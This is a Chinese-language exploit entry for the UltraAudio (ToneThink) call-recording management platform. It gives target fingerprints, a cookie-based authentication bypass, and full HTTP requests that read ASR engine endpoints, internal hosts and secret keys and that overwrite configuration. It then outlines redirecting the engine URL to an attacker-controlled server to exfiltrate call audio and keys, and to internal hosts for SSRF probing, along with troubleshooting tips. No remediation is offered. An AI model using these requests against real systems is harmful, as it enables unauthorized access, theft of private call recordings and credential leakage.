# UltraAudio(ToneThink) asrConfig 引擎 URL 可控：set_config 写原语 → 内网 SSRF 探针 / 通话音频+密钥外带

## 前置条件
1. 目标为 UltraAudio（ToneThink）录音集中管理平台，指纹：GET / 返回「UltraAudio 平台管理」Layui 首页，端口常见 6062。
2. 零鉴权：任意请求带 Cookie `callthink_admin_login_uid=admin` 即可调用 /ut_admin/ 接口。
3. 触发 ASR 请求需平台流水线实际处理录音（DB 中 LOG_HD/log 表存在 CHAT_CONTENT 为 NULL 的待识别行，如 LOG_HD202611 当日表）；本验证只确认"URL 可写"，未确认"写入后会被请求"。

## 复现步骤

### 1) 读全部 ASR 引擎端点（拿内网拓扑 + 密钥）
```
GET /ut_admin/get_config/asrConfig HTTP/1.1
Cookie: callthink_admin_login_uid=admin
```
判据：返回 `{"ret":"OK"}`，含全部引擎 URL/密钥字段：
- QX_LOCAL-APP_URL=http://127.0.0.1:15057/UTOS/recognize
- XIAOAI_LOCAL=http://127.0.0.1:9090/api/v2/batchRecog
- ALIYUN_LOCAL=http://127.0.0.1:8101/stream/v1/filetrans
- BAIDU_LOCAL=http://127.0.0.1:8101/api/vprDiarizationAsr/v1/diaRecog
- XF-APP_URL=168.168.165.8（新内网主机，无端口信息）
- ALIYUN_OPEN-APP_URL=172.17.49.213:10096（新内网主机）
- QX_LOCAL-APP_KEY / XF-APP_ID / XF-SECRET / ASR_ID / dateBegin

### 2) 确认 set_config 对 asrConfig/ShowDebug 写原语成立
```
POST /ut_admin/set_config/ShowDebug HTTP/1.1
Cookie: callthink_admin_login_uid=admin
Content-Type: application/x-www-form-urlencoded

chkasr=1&chklogging=1&chktcp=1&chkwarning=1&chkerr=1&chkcalllog=1&chkdebug=1
```
判据：返回 `OK:设置成功`；再 GET get_config 复读，上述字段应全部变 1。
（实测仅 chkdefaut 因字段名拼写差异未生效——说明服务端逐字段处理，字段名必须与 get_config 输出的键完全一致。）

### 3) 扩展利用（候选，未实测触发）
- 把某引擎 URL 改为 `http://内网host:port/xxx` → 平台处理录音时 POST 音频+密钥到该地址；若目标端口服务把请求/日志回显（如带 /log 的调试回显），可作为内网 SSRF 端口/服务探测探针。
- 把 URL 改为外部自建 HTTP 捕获服务 → 直接收取通话音频与引擎密钥（数据外带）。
- 改完务必 get_config 复读确认字段持久，并记录原值以便恢复。

## 失败常见原因
- 写入后 get_config 复读值未变：该字段可能服务端只读或键名拼写不符（逐键比对 get_config 输出）。
- 改 URL 后无流量出网：平台当日无待识别录音行（CHAT_CONTENT NULL），属未触发而非不通；可等新录音入库或自造 pending 行。
- 面板走反向代理/内网才处理录音：从公网 6062 写配置，实际发起 ASR 请求的是内网 worker，注意出网路径可能不走公网。

## 关联
- 同平台 get_config 全系列零鉴权读取（MySQL root/FTP/ASR 密钥）：见条目 ultraaudio-tonethink-ut-admin-get-config-full-unauth-db-ftp（id 580）。
- 本条与其互补：580 是"读"，本条是"写"。